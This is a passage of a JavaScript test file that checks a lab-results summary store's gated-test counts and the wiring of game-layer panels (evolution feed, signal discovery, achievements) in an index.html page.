      expect(s.quantLab).toEqual({ files: 2, gatedTests: 118, passes: 0 });
    } finally {
      fs.rmSync(base, { recursive: true, force: true });
    }
  });

  it("fixture: without a sibling quant-lab the registry is the floor (115, 0 passes)", () => {
    const base = fs.mkdtempSync(path.join(os.tmpdir(), "p9c-lab-"));
    try {
      const repo = path.join(base, "repo");
      fs.mkdirSync(path.join(repo, "strategies"), { recursive: true });
      fs.writeFileSync(
        path.join(repo, "strategies", "failed-strategies.json"),
        JSON.stringify({ totals: { labFailures: 115, labPasses: 0 } })
      );
      const s = new LAB.LabResultsStore({ rootDir: repo }).getSummary();
      expect(s.totals).toEqual({ gatedTests: 115, passes: 0 });
      expect(s.quantLab).toBe(null);
    } finally {
      fs.rmSync(base, { recursive: true, force: true });
    }
  });

  it("fixture: an empty directory still returns an empty summary, not an error", () => {
    const tmp = fs.mkdtempSync(path.join(os.tmpdir(), "p9c-lab-"));
    try {
      const s = new LAB.LabResultsStore({ rootDir: tmp }).getSummary();
      expect(s.totals).toEqual({ gatedTests: 0, passes: 0 });
      expect(s.registry).toBe(null);
      expect(s.quantLab).toBe(null);
    } finally {
      fs.rmSync(tmp, { recursive: true, force: true });
    }
  });

  it("real repo: totals are the verified 118 tests, 0 passes (108 ROUND + 115 registry + 118 quant-lab)", () => {
    const s = new LAB.LabResultsStore({ rootDir: __dirname }).getSummary();
    expect(s.totals.gatedTests).toBe(118);
    expect(s.totals.passes).toBe(0);
    expect(s.registry.gatedTests).toBe(115);
    expect(s.quantLab.gatedTests).toBe(118);
    expect(s.passedFamilies).toEqual([]);
  });
});

describe("Phase 9 Worker C — index.html wiring", () => {
  const fs = require("fs");

  it("learn panel has the feed, discovery and achievements sections, and the glue is wired", () => {
    const html = fs.readFileSync("./index.html", "utf8");
    expect(html).toContain('<script src="services/Phase9GameLayer.js" defer></script>');
    expect(html).toContain('id="evolutionFeed"');
    expect(html).toContain('id="signalDiscovery"');
    expect(html).toContain('id="gameAchievements"');
    expect(html).toContain("Achievements — Game Only");
    // Glue: panel open renders all three; evolution fetch renders the feed.
    expect(html).toContain("renderSignalDiscovery(); renderGameAchievements();");
    expect(html).toContain("renderEvolutionFeed(events);");
    expect(html).toContain("renderEvolutionFeed([]);");
    expect(html).toContain("renderEvolutionFeed(null, true);");
    // Counter hooks: real SSIE view, real paper decision, real evolution event.
    expect(html).toContain("gameAchievementsMark('ssie-viewed')");
    expect(html).toContain("gameAchievementsMark('decision-observed')");
    expect(html).toContain("gameAchievementsMark('evolution-event-seen', events.length)");
    // The paper-decision hook counts paper only — live fills are excluded.
    expect(html).toContain("!bot.lastTrade.live && typeof gameAchievementsMark === 'function'");
    // Discovery reads the live gate endpoint; the earn panel is untouched.
    expect(html).toContain("fetch('/api/lab-results')");
    expect(html).toContain("earn-dashboard.js");
    // No stale lab count left in the SSIE footer (was 0/115, lab is 118).
    expect(html.includes("lab gate (0/115)")).toBe(false);
  });
});

run().catch((error) => {
  console.error("❌ Test runner failed:", error);
  process.exitCode = 1;
});
